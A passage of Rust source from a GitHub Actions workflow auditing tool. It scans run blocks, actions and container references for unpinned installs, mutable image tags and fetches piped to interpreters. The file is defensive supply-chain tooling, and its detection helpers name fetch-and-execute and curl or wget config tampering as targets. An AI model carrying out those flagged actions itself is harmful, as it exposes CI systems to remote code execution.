use anyhow::{Context, Result};
use serde_norway::Value;
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::collections::HashSet;
use std::fmt::Write as _;
use std::path::Path;
use std::process::ExitCode;
use std::sync::{Arc, LazyLock, Mutex};

use crate::audit_fetches::{DYNAMIC, FetchKind, Reading, SourceFetches};
use crate::audit_packages;
use crate::audit_patterns::{
    self, DOCKER_PATTERNS, DOCKER_URL_PATTERNS, JS_PATTERNS, JS_URL_PATTERNS,
    PS_INSTALL_MODULE_UNVERSIONED, PY_PATTERNS, PY_URL_PATTERNS, Pattern,
    SH_CARGO_INSTALL_UNVERSIONED, SH_GEM_INSTALL_UNVERSIONED, SH_GH_RELEASE_LATEST,
    SH_NPM_UNVERSIONED, SH_NPX_UNVERSIONED, SH_PIP_GIT_URL_UNVERSIONED, SH_PIP_UNVERSIONED,
    SH_PIPX_UNVERSIONED, SH_UV_TOOL_INSTALL_UNVERSIONED, SH_UVX_UNVERSIONED, SHELL_PATTERNS,
    SHELL_PIPE_PATTERNS, SHELL_URL_PATTERNS, cargo_install_has_version, extract_urls,
    gem_install_has_version, gh_release_has_tag, npm_install_has_version, npx_has_version,
    pip_git_url_has_ref, pip_install_has_version, pipx_install_has_version,
    ps_install_has_required_version, url_has_version, uv_tool_install_has_version, uvx_has_version,
};
use crate::audit_shell::{
    FileArtifactEvent, UNKNOWN_FETCH_OUTPUT, checksum_verifies_target_with_material_policy_at,
    docker_run_documents, docker_unpinned_images, fetch_output_targets, fetch_piped_to_interpreter,
    file_artifact_events, git_clone_has_bound_sha_checkout, has_unpinned_git_clone,
    imports_runtime_gpg_key_at, is_shell_comment_line, join_continuations,
    join_docker_continuations, mutates_curl_config, mutates_wget_config, mutates_wget_config_file,
    nested_stage_words, non_literal_fetch_targets, shell_quotes_close, shell_urls,
    shell_urls_are_literal, url_piped_to_jq,
};
use crate::audit_source::{
    ActionScanStatus, remote_action_scan_key, scan_action_source, scan_local_action_source_graph,
    short_sha,
};
use crate::audited_actions::AUDIT_RULES_VERSION;
use crate::audited_actions::{AuditSource, AuditedActions};
use crate::auth;
use crate::config::{Config, WorkflowDigest};
use crate::github::GitHubClient;
use crate::output::{
    AcceptedFinding, AuditFinding, AuditMatch, AuditReport, sanitize_for_terminal,
};
use crate::workflow;
use colored::Colorize;
use regex::Regex;

/// Reason string for matches allowed via the `trusted-hosts` config list.
/// Shared between the allow site and the repo-config notice that counts them.
pub(crate) const REASON_TRUSTED_HOST: &str = "trusted host";
/// Reason string for matches allowed via `extra-data-formats` config entries.
pub(crate) const REASON_EXTRA_DATA_FORMAT: &str = "extra data format URL";

struct PkgRule {
    /// Whether one pipeline stage installs without a version, or `None` when
    /// it does not hold the command.
    unpinned: fn(&[String]) -> Option<bool>,
    /// Decides for text the shell parser cannot split into the command.
    regex: &'static LazyLock<Regex>,
    is_pinned: fn(&str) -> bool,
    description: &'static str,
    severity: audit_patterns::Severity,
}

static PKG_RULES: &[PkgRule] = &[
    PkgRule {
        unpinned: audit_packages::pip_install_unpinned,
        regex: &SH_PIP_UNVERSIONED,
        is_pinned: pip_install_has_version,
        description: "pip install without version pin",
        severity: audit_patterns::Severity::Low,
    },
    PkgRule {
        unpinned: audit_packages::npm_install_unpinned,
        regex: &SH_NPM_UNVERSIONED,
        is_pinned: npm_install_has_version,
        description: "npm install without version pin",
        severity: audit_patterns::Severity::Low,
    },
    PkgRule {
        unpinned: audit_packages::cargo_install_unpinned,
        regex: &SH_CARGO_INSTALL_UNVERSIONED,
        is_pinned: cargo_install_has_version,
        description: "cargo install without --version pin",
        severity: audit_patterns::Severity::Low,
    },
    PkgRule {
        unpinned: audit_packages::gem_install_unpinned,
        regex: &SH_GEM_INSTALL_UNVERSIONED,
        is_pinned: gem_install_has_version,
        description: "gem install without version pin",
        severity: audit_patterns::Severity::Low,
    },
    PkgRule {
        unpinned: audit_packages::npx_unpinned,
        regex: &SH_NPX_UNVERSIONED,
        is_pinned: npx_has_version,
        description: "npx without version pin — fetches and executes latest on every run",
        severity: audit_patterns::Severity::Medium,
    },
    PkgRule {
        unpinned: audit_packages::pipx_install_unpinned,
        regex: &SH_PIPX_UNVERSIONED,
        is_pinned: pipx_install_has_version,
        description: "pipx install without version pin",
        severity: audit_patterns::Severity::Low,
    },
    PkgRule {
        unpinned: audit_packages::uv_tool_install_unpinned,
        regex: &SH_UV_TOOL_INSTALL_UNVERSIONED,
        is_pinned: uv_tool_install_has_version,
        description: "uv tool install without version pin",
        severity: audit_patterns::Severity::Low,
    },
    PkgRule {
        unpinned: audit_packages::uvx_unpinned,
        regex: &SH_UVX_UNVERSIONED,
        is_pinned: uvx_has_version,
        description: "uvx without version pin — fetches and executes latest on every run",
        severity: audit_patterns::Severity::Medium,
    },
    PkgRule {
        unpinned: audit_packages::powershell_install_unpinned,
        regex: &PS_INSTALL_MODULE_UNVERSIONED,
        is_pinned: ps_install_has_required_version,
        description: "PowerShell Install-Module/Install-Script without -RequiredVersion",
        severity: audit_patterns::Severity::Medium,
    },
    PkgRule {
        unpinned: audit_packages::pip_git_unpinned,
        regex: &SH_PIP_GIT_URL_UNVERSIONED,
        is_pinned: pip_git_url_has_ref,
        description: "pip install git+URL without @<ref> — tracks default branch HEAD",
        severity: audit_patterns::Severity::Medium,
    },
];

/// Any command the rules above or the release download rule look for.
static INSTALL_COMMAND_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\b(?:install|npm|npx|uvx|download)\b|\bInstall-").unwrap());

/// Accumulates findings and (when verbose) allowed matches during a scan.
///
/// `push_allowed` is a no-op when `verbose` is false, so callers can record
/// matches unconditionally without caring about the flag.
pub struct AuditCollector {
    pub findings: Vec<AuditFinding>,
    pub allowed: Vec<AuditMatch>,
    pub coverage_failures: Vec<String>,
    pub(crate) explain_coverage: bool,
    pub verbose: bool,
    /// Matches allowed via `trusted-hosts` — counted regardless of verbosity
    /// so the repo-config notice doesn't depend on `--verbose`.
    pub trusted_host_allowed: usize,
    /// Matches allowed via `extra-data-formats` — counted regardless of
    /// verbosity so repo-config notices surface score shaping.
    pub extra_data_format_allowed: usize,
    /// Set when a source's calls could not all be read, for the caller that
    /// scanned it to take.
    pub(crate) unread_source: bool,
    allowed_count: usize,
}

impl AuditCollector {
    pub fn new(verbose: bool) -> Self {
        Self {
            findings: Vec::new(),
            allowed: Vec::new(),
            coverage_failures: Vec::new(),
            explain_coverage: false,
            verbose,
            trusted_host_allowed: 0,
            extra_data_format_allowed: 0,
            unread_source: false,
            allowed_count: 0,
        }
    }

    pub(crate) fn for_audit(verbose: bool) -> Self {
        Self {
            explain_coverage: true,
            ..Self::new(verbose)
        }
    }

    pub fn push_finding(&mut self, finding: AuditFinding) {
        self.findings.push(finding);
    }

    pub(crate) fn take_coverage_failures(&mut self) -> Vec<String> {
        let mut failures = std::mem::take(&mut self.coverage_failures);
        failures.sort();
        failures.dedup();
        failures
    }

    pub(crate) fn has_matches(&self) -> bool {
        !self.findings.is_empty() || self.allowed_count > 0
    }

    pub fn push_allowed(&mut self, allowed: AuditMatch) {
        self.allowed_count += 1;
        if allowed.reason == REASON_TRUSTED_HOST {
            self.trusted_host_allowed += 1;
        }
        if allowed.reason == REASON_EXTRA_DATA_FORMAT {
            self.extra_data_format_allowed += 1;
        }
        if self.verbose {
            self.allowed.push(allowed);
        }
    }
}

pub async fn run(
    repo_root: &Path,
    json: bool,
    sarif: bool,
    verbose: bool,
    no_audited_catalog: bool,
    config: &Config,
) -> Result<ExitCode> {
    // Machine-readable formats must keep stdout clean.
    let quiet = json || sarif;

    let token = auth::resolve_token().await;
    let client = token.as_ref().map(|t| GitHubClient::new(t.clone()));
    let had_token = client.is_some();

    let files = workflow::find_workflows(repo_root)?;
    let mut collector = AuditCollector::for_audit(verbose);
    let mut scanned_actions: HashSet<String> = HashSet::new();
    let mut completed_actions: HashSet<String> = HashSet::new();
    let mut audited = AuditedActions::new(config.fetch_remote);
    let mut audited_bundled = 0usize;
    let mut audited_local_cache = 0usize;
    let mut audited_remote = 0usize;
    let mut scanned_fresh = 0usize;
    let mut scanned_unpinned_branch = 0usize;
    let mut scanned_unpinned_sliding = 0usize;
    let mut ignored = 0usize;
    let mut external_skipped: HashSet<String> = HashSet::new();
    let mut coverage_failures = Vec::new();
    let mut workflow_digests = HashMap::new();
    let mut workflow_context_digests = HashMap::new();
    if config.is_repo_local() {
        for (index, entry) in config.accept_workflow_findings.iter().enumerate() {
            if let Err(problem) = entry.digest() {
                warn_unusable_workflow_acceptance(index, &entry.workflow, problem);
            }
        }
    }

    for file in &files {
        let display_name = workflow::display_path(file.path(), repo_root);
        let safe_display_name = sanitize_for_terminal(&display_name);
        if !quiet {
            eprintln!("Scanning {safe_display_name}");
        }

        let content = match workflow::read_workflow(file) {
            Ok(content) => content,
            Err(e) if workflow::is_unsafe_workflow_path(&e) => return Err(e),
            Err(e) => {
                // One unreadable/non-UTF-8 workflow shouldn't abort the scan.
                eprintln!(
                    "  {} {}: {}",
                    "skipped".yellow(),
                    safe_display_name,
                    sanitize_for_terminal(&e.to_string())
                );
                coverage_failures.push(format!("{display_name}: workflow could not be read: {e}"));
                continue;
            }
        };

        let mut workflow_digest = String::with_capacity(64);
        for byte in Sha256::digest(content.as_bytes()) {
            write!(workflow_digest, "{byte:02x}")?;
        }
        workflow_digests.insert(display_name.clone(), workflow_digest);
        if config.is_repo_local() {
            for (index, entry) in config.accept_workflow_findings.iter().enumerate() {
                if entry.workflow != display_name
                    || !matches!(entry.digest(), Ok(WorkflowDigest::Context(_)))
                {
                    continue;
                }
                match crate::workflow_fingerprint::context_digest(
                    &content,
                    &entry.ignore_action_revisions,
                ) {
                    Ok(digest) => {
                        workflow_context_digests.insert(index, digest);
                    }
                    Err(e) => {
                        warn_unusable_workflow_acceptance(index, &display_name, &format!("{e:#}"));
                    }
                }
            }
        }
        match extract_job_run_blocks(file.path(), &content) {
            Ok(jobs) => {
                for run_blocks in jobs {
                    let mut shell_state = ShellScanState::default();
                    for block in &run_blocks {
                        if !scan_run_block(
                            block,
                            &display_name,
                            "",
                            &mut collector,
                            config,
                            &mut shell_state,
                        ) {
                            coverage_failures.push(format!(
                                "{display_name}:{}: unsupported run shell `{}`",
                                block.line,
                                block.shell.as_deref().unwrap_or_default()
                            ));
                        }
                    }
                }
            }
            Err(e) => {
                // Unparsable YAML shouldn't sink the scan; the `uses:` regex
                // scan below still runs.
                eprintln!(
                    "  {} run-block scan of {}: {}",
                    "skipped".yellow(),
                    safe_display_name,
                    sanitize_for_terminal(&e.to_string())
                );
                coverage_failures.push(format!(
                    "{display_name}: run blocks could not be parsed: {e}"
                ));
            }
        }

        for unsupported in workflow::scan_unsupported_uses(&content) {
            coverage_failures.push(format!(
                "{display_name}:{}: unsupported uses target `{}`",
                unsupported.line_number, unsupported.value
            ));
        }

        for docker in workflow::scan_docker_refs(&content) {
            push_docker_ref_result(&docker, &display_name, &mut collector);
        }

        let mut actions = workflow::scan_content(&content);
        for action in workflow::scan_local_actions(&content) {
            // A reference that resolves to a real workflow file is a
            // reusable-workflow call, not an action directory, and every
            // workflow under a forge root is already enumerated and scanned in
            // its own right. Anything that does not resolve stays an action.
            if workflow::resolves_to_workflow_file(
                repo_root,
                &action.path,
                workflow::DEFAULT_FORGE_ROOTS,
            ) {
                continue;
            }
            let key = format!("local:{}", action.path);
            if !scanned_actions.insert(key.clone()) {
                continue;
            }

            if !quiet {
                eprintln!(
                    "  {} {}",
                    "Scanning local".blue(),
                    sanitize_for_terminal(&action.path)
                );
            }

            let findings_before = collector.findings.len();
            match scan_local_action_source_graph(repo_root, &action, &mut collector, config) {
                Ok((ActionScanStatus::Complete, nested)) => {
                    completed_actions.insert(key);
                    actions.extend(nested);
                }
                Ok((ActionScanStatus::Incomplete, nested)) => {
                    actions.extend(nested);
                    eprintln!(
                        "warning: incomplete scan of local action {}",
                        sanitize_for_terminal(&action.path)
                    );
                    coverage_failures.push(format!(
                        "{display_name}:{}: incomplete local action scan for {}",
                        action.line_number, action.path
                    ));
                }
                Err(e) => {
                    eprintln!(
                        "warning: could not scan local action {}: {}",
                        sanitize_for_terminal(&action.path),
                        sanitize_for_terminal(&e.to_string())
                    );
                    coverage_failures.push(format!(
                        "{display_name}:{}: local action {} could not be scanned: {e}",
                        action.line_number, action.path
                    ));
                }
            }
            for finding in collector.findings.iter_mut().skip(findings_before) {
                finding.workflow_file = Some(display_name.clone());
                finding.workflow_line = Some(action.line_number);
            }
        }

        if let Some(client) = &client {
            for action in &actions {
                let key = remote_action_scan_key(action);
                if !scanned_actions.insert(key.clone()) {
                    continue;
                }

                if config.is_action_ignored(&action.owner_repo()) {
                    ignored += 1;
                    if !quiet {
                        eprintln!(
                            "  {}@{} {}",
                            sanitize_for_terminal(&action.full_name()),
                            sanitize_for_terminal(short_sha(&action.ref_string)),
                            "ignored".dimmed()
                        );
                    }
                    continue;
                }

                if !no_audited_catalog
                    && let Some(source) = audited
                        .check(
                            &action.owner,
                            &action.repo,
                            action.subpath.as_deref(),
                            &action.ref_string,
                        )
                        .await
                {
                    completed_actions.insert(key);
                    match source {
                        AuditSource::Bundled => audited_bundled += 1,
                        AuditSource::LocalCache => audited_local_cache += 1,
                        AuditSource::Remote => audited_remote += 1,
                    }
                    if !quiet {
                        eprintln!(
                            "  {}@{} {} ({})",
                            sanitize_for_terminal(&action.full_name()),
                            sanitize_for_terminal(short_sha(&action.ref_string)),
                            "audited".green(),
                            source.label()
                        );
                    }
                    continue;
                }

                let pinned = matches!(
                    action.ref_type,
                    workflow::RefType::Sha | workflow::RefType::Tag
                );

                if !quiet {
                    if pinned {
                        eprintln!(
                            "  {} {}@{}",
                            "Fetching".blue(),
                            sanitize_for_terminal(&action.full_name()),
                            sanitize_for_terminal(short_sha(&action.ref_string))
                        );
                    } else {
                        eprintln!(
                            "  {} {}@{} {}",
                            "Fetching".blue(),
                            sanitize_for_terminal(&action.full_name()),
                            sanitize_for_terminal(short_sha(&action.ref_string)),
                            "(unpinned)".yellow()
                        );
                    }
                }

                let findings_before = collector.findings.len();
                match scan_action_source(client, action, &mut collector, config).await {
                    Ok(scan_status) => {
                        if scan_status == ActionScanStatus::Complete {
                            completed_actions.insert(key);
                            match action.ref_type {
                                workflow::RefType::Sha | workflow::RefType::Tag => {
                                    scanned_fresh += 1;
                                }
                                workflow::RefType::SlidingTag => {
                                    scanned_unpinned_sliding += 1;
                                }
                                workflow::RefType::Branch => {
                                    scanned_unpinned_branch += 1;
                                }
                            }
                        } else {
                            eprintln!(
                                "warning: incomplete scan of {}; clean verdict not cached",
                                sanitize_for_terminal(&action.full_name())
                            );
                            coverage_failures.push(format!(
                                "{display_name}:{}: incomplete source scan for {}",
                                action.line_number,
                                action.full_name()
                            ));
                        }
                        // Only cache clean verdicts for SHA refs — tag and branch
                        // contents can move after the verdict.
                        if scan_status == ActionScanStatus::Complete
                            && collector.findings.len() == findings_before
                            && action.ref_type == workflow::RefType::Sha
                        {
                            let tag = action.tag_comment.as_deref().unwrap_or(&action.ref_string);
                            audited.cache_clean(
                                &action.owner,
                                &action.repo,
                                action.subpath.as_deref(),
                                &action.ref_string,
                                tag,
                                config,
                            );
                        }
                    }
                    Err(e) => {
                        let error = format!("{e:#}");
                        eprintln!(
                            "warning: could not scan {}: {}",
                            sanitize_for_terminal(&action.full_name()),
                            sanitize_for_terminal(&error)
                        );
                        coverage_failures.push(format!(
                            "{display_name}:{}: {} could not be scanned: {error}",
                            action.line_number,
                            action.full_name()
                        ));
                    }
                }
                // Partial graph failures still carry findings from inspected nodes.
                for finding in collector.findings.iter_mut().skip(findings_before) {
                    finding.workflow_file = Some(display_name.clone());
                    finding.workflow_line = Some(action.line_number);
                }
            }
        } else {
            for action in actions {
                let key = remote_action_scan_key(&action);
                if !scanned_actions.insert(key.clone()) {
                    continue;
                }
                if config.is_action_ignored(&action.owner_repo()) {
                    ignored += 1;
                    continue;
                }
                if !no_audited_catalog
                    && let Some(source) = audited
                        .check(
                            &action.owner,
                            &action.repo,
                            action.subpath.as_deref(),
                            &action.ref_string,
                        )
                        .await
                {
                    completed_actions.insert(key);
                    match source {
                        AuditSource::Bundled => audited_bundled += 1,
                        AuditSource::LocalCache => audited_local_cache += 1,
                        AuditSource::Remote => audited_remote += 1,
                    }
                    if !quiet {
                        eprintln!(
                            "  {}@{} {} ({})",
                            sanitize_for_terminal(&action.full_name()),
                            sanitize_for_terminal(short_sha(&action.ref_string)),
                            "audited".green(),
                            source.label()
                        );
                    }
                } else {
                    external_skipped.insert(key);
                }
            }
        }
    }

    if !external_skipped.is_empty() {
        coverage_failures.push(format!(
            "{} external action{} skipped because no GitHub token was available",
            external_skipped.len(),
            if external_skipped.len() == 1 {
                " was"
            } else {
                "s were"
            }
        ));
    }

    if !quiet && !files.is_empty() {
        eprintln!();
    }

    let workflow_accepted = accept_workflow_findings(
        &mut collector.findings,
        &workflow_digests,
        &workflow_context_digests,
        config,
    );
    let action_accepted = accept_action_findings(&mut collector.findings, config);
    let before_filters = collector.findings.len();
    collector.findings.retain(|f| {
        config.meets_severity(&f.severity) && !config.is_pattern_ignored(&f.description)
    });
    let suppressed = before_filters - collector.findings.len();

    // When auditing a repo you don't control, its own .pinprick.toml must not
    // silently set audit policy — say what it changed and how to opt out.
    if config.is_repo_local() {
        let trusted_host_allowed = collector.trusted_host_allowed;
        let mut parts = Vec::new();
        if !workflow_accepted.is_empty() {
            parts.push(format!(
                "workflow findings accepted: {}",
                workflow_accepted.len()
            ));
        }
        if !action_accepted.is_empty() {
            parts.push(format!(
                "action findings accepted: {}",
                action_accepted.len()
            ));
        }
        if suppressed > 0 {
            parts.push(format!("findings suppressed: {suppressed}"));
        }
        if ignored > 0 {
            parts.push(format!("actions skipped: {ignored}"));
        }
        if trusted_host_allowed > 0 {
            parts.push(format!("trusted-host fetches: {trusted_host_allowed}"));
        }
        if collector.extra_data_format_allowed > 0 {
            parts.push(format!(
                "extra-data-format fetches: {}",
                collector.extra_data_format_allowed
            ));
        }
        if !parts.is_empty() {
            eprintln!(
                "note: the scanned repo's .pinprick.toml affected results ({}) — rerun with --no-repo-config to ignore it",
                parts.join(", ")
            );
        }
    }

    collector
        .findings
        .sort_by_key(|f| match f.severity.as_str() {
            "high" => 0,
            "medium" => 1,
            _ => 2,
        });

    let accepted = workflow_accepted
        .into_iter()
        .chain(action_accepted)
        .collect();
    let has_findings = !collector.findings.is_empty();
    for failure in collector.take_coverage_failures() {
        eprintln!(
            "warning: {}",
            crate::output::sanitize_for_terminal(&failure)
        );
        coverage_failures.push(failure);
    }
    coverage_failures.sort();
    coverage_failures.dedup();
    let coverage_complete = coverage_failures.is_empty();
    let report = AuditReport {
        actions_scanned: completed_actions.len(),
        findings: collector.findings,
        accepted,
        allowed: collector.allowed,
        had_token,
        rules_version: AUDIT_RULES_VERSION,
        audited_bundled,
        audited_local_cache,
        audited_remote,
        scanned_fresh,
        scanned_unpinned_branch,
        scanned_unpinned_sliding,
        ignored,
        external_actions_skipped: external_skipped.len(),
        coverage_complete,
        coverage_failures,
    };

    if sarif {
        report.print_sarif();
    } else if json {
        report.print_json();
    } else {
        report.print_human(verbose);
    }

    if !coverage_complete {
        Ok(ExitCode::from(2))
    } else if has_findings {
        Ok(ExitCode::from(1))
    } else {
        Ok(ExitCode::SUCCESS)
    }
}

/// A stale digest is routine after a workflow edit, but an entry that can never
/// match would otherwise leave its finding to reappear without explanation.
fn warn_unusable_workflow_acceptance(index: usize, workflow: &str, problem: &str) {
    eprintln!(
        "warning: accept-workflow-findings entry {} ({}) accepts nothing: {}",
        index + 1,
        sanitize_for_terminal(workflow),
        sanitize_for_terminal(problem)
    );
}

fn accept_workflow_findings(
    findings: &mut Vec<AuditFinding>,
    workflow_digests: &HashMap<String, String>,
    workflow_context_digests: &HashMap<usize, String>,
    config: &Config,
) -> Vec<AcceptedFinding> {
    // Only the bytes read through workflow discovery can authorize an acceptance.
    // Action findings, unreadable files, and global configuration never qualify.
    if !config.is_repo_local() || config.accept_workflow_findings.is_empty() {
        return Vec::new();
    }
    let mut accepted = Vec::new();
    let mut remaining = Vec::new();
    for finding in findings.drain(..) {
        let acceptance =
            config
                .accept_workflow_findings
                .iter()
                .enumerate()
                .find(|(index, entry)| {
                    finding.action.is_empty()
                        && finding.workflow_file.is_none()
                        && entry.workflow == finding.source_file
                        && match entry.digest() {
                            Ok(WorkflowDigest::Exact(digest)) => {
                                workflow_digests.get(&entry.workflow).map(String::as_str)
                                    == Some(digest)
                            }
                            Ok(WorkflowDigest::Context(digest)) => {
                                workflow_context_digests.get(index).map(String::as_str)
                                    == Some(digest)
                            }
                            Err(_) => false,
                        }
                        && entry.category == finding.category
                        && entry.severity == finding.severity
                        && entry.description == finding.description
                        && entry.command == finding.pattern_matched
                        && !entry.reason.trim().is_empty()
                });
        if let Some((_, entry)) = acceptance {
            accepted.push(AcceptedFinding {
                finding,
                reason: entry.reason.clone(),
                workflow_sha256: entry.workflow_sha256.clone(),
                workflow_context_sha256: entry.workflow_context_sha256.clone(),
                ignore_action_revisions: entry.ignore_action_revisions.clone(),
            });
        } else {
            remaining.push(finding);
        }
    }
    *findings = remaining;
    accepted
}

/// Accepts findings in remote action files that repository policy reviewed
/// exactly. The action may be at any revision, so a changed command, file, or
/// finding needs renewed review; local actions and global configuration never
/// qualify. Each entry accepts one occurrence per revision, so a release that
/// repeats the reviewed command still reports the copy.
fn accept_action_findings(
    findings: &mut Vec<AuditFinding>,
    config: &Config,
) -> Vec<AcceptedFinding> {
    if !config.is_repo_local() || config.accept_action_findings.is_empty() {
        return Vec::new();
    }
    let mut accepted = Vec::new();
    let mut remaining = Vec::new();
    let mut used = HashSet::new();
    for finding in findings.drain(..) {
        let acceptance = finding.origin.as_ref().and_then(|origin| {
            config
                .accept_action_findings
                .iter()
                .enumerate()
                .find(|(index, entry)| {
                    !used.contains(&(*index, origin.revision.clone()))
                        && same_action(&entry.action, &origin.action)
                        && entry.path == origin.path
                        && entry.category == finding.category
                        && entry.severity == finding.severity
                        && entry.description == finding.description
                        && entry.command == finding.pattern_matched
                        && !entry.reason.trim().is_empty()
                })
                .map(|(index, entry)| {
                    used.insert((index, origin.revision.clone()));
                    entry
                })
        });
        match acceptance {
            Some(entry) => accepted.push(AcceptedFinding {
                reason: entry.reason.clone(),
                finding,
                workflow_sha256: None,
                workflow_context_sha256: None,
                ignore_action_revisions: Vec::new(),
            }),
            None => remaining.push(finding),
        }
    }
    *findings = remaining;
    accepted
}

/// Whether two `owner/repo[/subpath]` names are one action. GitHub matches
/// owners and repositories case-insensitively but paths within them exactly.
fn same_action(configured: &str, scanned: &str) -> bool {
    let split = |name: &str| {
        let mut parts = name.splitn(3, '/');
        let owner = parts.next().unwrap_or_default().to_ascii_lowercase();
        let repo = parts.next().unwrap_or_default().to_ascii_lowercase();
        (owner, repo, parts.next().map(str::to_string))
    };
    split(configured) == split(scanned)
}

/// Surface `uses: docker://…` container refs. A digest-pinned image is the
/// container analog of a SHA pin and is recorded as an allowed match;
/// `:latest`/untagged floats with the registry (high), and a named tag is
/// mutable and can be re-pushed (medium). No token or network is needed —
/// the classification is purely syntactic.
pub(crate) fn push_docker_ref_result(
    docker: &workflow::DockerRef,
    source_file: &str,
    collector: &mut AuditCollector,
) {
    let action = docker.uses_ref();
    match docker.pin {
        workflow::DockerPin::Digest => collector.push_allowed(AuditMatch::new(
            &audit_patterns::Severity::Low,
            &audit_patterns::Category::DockerUnpinned,
            &action,
            source_file,
            docker.line_number,
            &docker.raw_line,
            "digest-pinned image",
        )),
        workflow::DockerPin::Tag => collector.push_finding(AuditFinding::new(
            &audit_patterns::Severity::Medium,
            &audit_patterns::Category::DockerUnpinned,
            &action,
            source_file,
            docker.line_number,
            &docker.raw_line,
            format!(
                "container action image `{}` uses a mutable tag, not a digest",
                docker.image
            ),
        )),
        workflow::DockerPin::Latest => collector.push_finding(AuditFinding::new(
            &audit_patterns::Severity::High,
            &audit_patterns::Category::DockerUnpinned,
            &action,
            source_file,
            docker.line_number,
            &docker.raw_line,
            format!("container action uses unpinned image `{}`", docker.image),
        )),
    }
}

#[cfg(test)]
pub fn extract_run_blocks(path: &Path, content: &str) -> Result<Vec<(usize, String)>> {
    Ok(extract_job_run_blocks(path, content)?
        .into_iter()
        .flatten()
        .map(|block| (block.line, block.content))
        .collect())
}

pub(crate) struct WorkflowRunBlock {
    pub(crate) line: usize,
    pub(crate) content: String,
    pub(crate) working_directory: Option<String>,
    pub(crate) shell: Option<String>,
}

pub(crate) fn extract_job_run_blocks(
    path: &Path,
    content: &str,
) -> Result<Vec<Vec<WorkflowRunBlock>>> {
    let yaml: Value =
        serde_norway::from_str(content).with_context(|| format!("parsing {}", path.display()))?;

    let mut jobs_with_blocks = Vec::new();
    let mut cursor: usize = 0; // 0-based line index, monotonically advancing
    let workflow_working_directory = run_working_directory(&yaml);
    let workflow_shell = run_shell(&yaml);

    // Walk jobs.*.steps[].run, including nested parallel groups.
    // serde_norway's Mapping preserves insertion order, so iterating here
    // visits `run:` blocks in document order and we can anchor each one at
    // the next matching line, never earlier ones.
    if let Some(jobs) = yaml.get("jobs").and_then(|j| j.as_mapping()) {
        for (_job_name, job) in jobs {
            let mut blocks = Vec::new();
            if let Some(steps) = job.get("steps") {
                let job_working_directory =
                    run_working_directory(job).or(workflow_working_directory);
                for mut block in collect_step_run_blocks(
                    steps,
                    job_working_directory,
                    run_shell(job).or(workflow_shell),
                ) {
                    let (line, next_cursor) = find_run_line(content, &block.content, cursor);
                    cursor = next_cursor;
                    // Line 0 (not found) is kept — the block is still
                    // scanned, just unanchored.
                    block.line = line;
                    blocks.push(block);
                }
            }
            if !blocks.is_empty() {
                jobs_with_blocks.push(blocks);
            }
        }
    }

    Ok(jobs_with_blocks)
}

fn run_working_directory(value: &Value) -> Option<&str> {
    value
        .get("defaults")
        .and_then(|defaults| defaults.get("run"))
        .and_then(|run| run.get("working-directory"))
        .and_then(Value::as_str)
}

fn run_shell(value: &Value) -> Option<&str> {
    value
        .get("defaults")
        .and_then(|defaults| defaults.get("run"))
        .and_then(|run| run.get("shell"))
        .map(|shell| shell.as_str().unwrap_or_default())
}

/// Collect the `run:` block bodies under a `steps:` sequence in document
/// order, descending into `parallel:` groups.
///
/// GitHub documents `parallel:` as a sequence of steps, so a nested group is
/// walked exactly like the top-level `steps:` list — which also covers
/// `parallel:` nested inside `parallel:`. A `background: true` step keeps its
/// own `run:` key and is collected like any other step. Steps without a `run:`
/// (`uses:`, `wait:`, `cancel:`) contribute nothing.
pub(crate) fn collect_step_run_blocks<'a>(
    steps: &'a Value,
    default_working_directory: Option<&'a str>,
    default_shell: Option<&'a str>,
) -> Vec<WorkflowRunBlock> {
    fn collect<'a>(
        steps: &'a Value,
        default_working_directory: Option<&'a str>,
        default_shell: Option<&'a str>,
        runs: &mut Vec<WorkflowRunBlock>,
    ) {
        let Some(sequence) = steps.as_sequence() else {
            return;
        };

        for step in sequence {
            let Some(mapping) = step.as_mapping() else {
                continue;
            };
            let working_directory = step
                .get("working-directory")
                .and_then(Value::as_str)
                .or(default_working_directory);
            let shell = step
                .get("shell")
                .map(|shell| shell.as_str().unwrap_or_default())
                .or(default_shell);
            for (key, value) in mapping {
                match key.as_str() {
                    Some("run") => {
                        if let Some(run) = value.as_str() {
                            runs.push(WorkflowRunBlock {
                                line: 0,
                                content: run.to_string(),
                                working_directory: working_directory.map(str::to_string),
                                shell: shell.map(str::to_string),
                            });
                        }
                    }
                    Some("parallel") => collect(value, working_directory, shell, runs),
                    _ => {}
                }
            }
        }
    }

    let mut runs = Vec::new();
    collect(steps, default_working_directory, default_shell, &mut runs);
    runs
}

pub(crate) fn scan_run_block(
    block: &WorkflowRunBlock,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
    state: &mut ShellScanState,
) -> bool {
    let shell = block.shell.as_deref().unwrap_or("bash");
    let executable = shell
        .split_whitespace()
        .next()
        .unwrap_or_default()
        .rsplit('/')
        .next()
        .unwrap_or_default();
    if matches!(executable, "python" | "python3" | "node") {
        let findings_before = collector.findings.len();
        let allowed_before = collector.allowed.len();
        let allowed_count_before = collector.allowed_count;
        if executable == "node" {
            scan_js_content(&block.content, source_file, action_name, collector, config);
        } else {
            scan_py_content(&block.content, source_file, action_name, collector, config);
        }
        if collector.findings.len() > findings_before
            || collector.allowed_count > allowed_count_before
        {
            state.assume_unbound_download();
        }
        let complete = !std::mem::take(&mut collector.unread_source);
        let offset = block.line.saturating_sub(1);
        for finding in &mut collector.findings[findings_before..] {
            finding.line = finding.line.map(|line| line.saturating_add(offset));
        }
        for allowed in &mut collector.allowed[allowed_before..] {
            allowed.line = allowed.line.map(|line| line.saturating_add(offset));
        }
        return complete;
    }
    scan_shell_content_with_state_at(
        &block.content,
        source_file,
        block.line,
        action_name,
        collector,
        config,
        block.working_directory.as_deref(),
        state,
    );
    matches!(executable, "bash" | "sh" | "zsh" | "pwsh" | "powershell")
}

/// Locate the 1-based line of `run_content` in the raw file, starting the
/// search at `start` (0-based). Returns the line and the cursor to start the
/// next search at. A zero line means "not found"; the cursor is preserved.
///
/// Prefers an exact trimmed-line match so `echo hello` does not steal the
/// position of a longer line like `    echo hello world` that appears first.
/// Falls back to `contains` if no exact match is found past the cursor, which
/// preserves the prior behavior for run blocks that serde_norway normalized.
fn find_run_line(file_content: &str, run_content: &str, start: usize) -> (usize, usize) {
    let Some(first_line) = run_content.lines().next() else {
        return (0, start);
    };
    let trimmed = first_line.trim();
    if trimmed.is_empty() {
        return (0, start);
    }
    let run_line_count = run_content.lines().count();
    let mut contains_hit: Option<usize> = None;
    for (i, line) in file_content.lines().enumerate().skip(start) {
